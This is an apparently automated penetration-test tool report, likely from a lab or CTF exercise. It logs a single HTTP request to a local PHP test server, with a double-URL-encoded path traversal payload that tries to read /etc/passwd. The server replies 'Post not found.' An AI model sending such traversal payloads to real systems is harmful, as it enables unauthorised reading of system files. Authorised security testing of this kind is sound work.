# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: post_php_double_encoding_test
- **Call ID**: 3ELi5kPYpwdQ42fAWqqXkTmsjW1

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: 'root:'
method: GET
query-params: id=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/post.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32794/post.php)
[info] request packet (324 bytes):
GET /post.php?id=%25252e%25252e%25252f%25252e%25252e%25252f%25252e%25252e%25252f%25252e%25252e%25252f%25252e%25252e%25252f%25252e%25252e%25252fetc%25252fpasswd HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32794 is open
[info] dns: 153ns, connect: 174.44µs, server: 1.600213ms, total: 2.050396ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] request packet [size:324] saved to /home/djx/yakit-projects/temp/http-request-371896420.txt
[info] response packet [size:196] saved to /home/djx/yakit-projects/temp/http-response-635736947.txt
[info] response packet (196 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 10:27:49 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
[info] searching keyword pattern: root:
``````````

## STDERR

(empty)
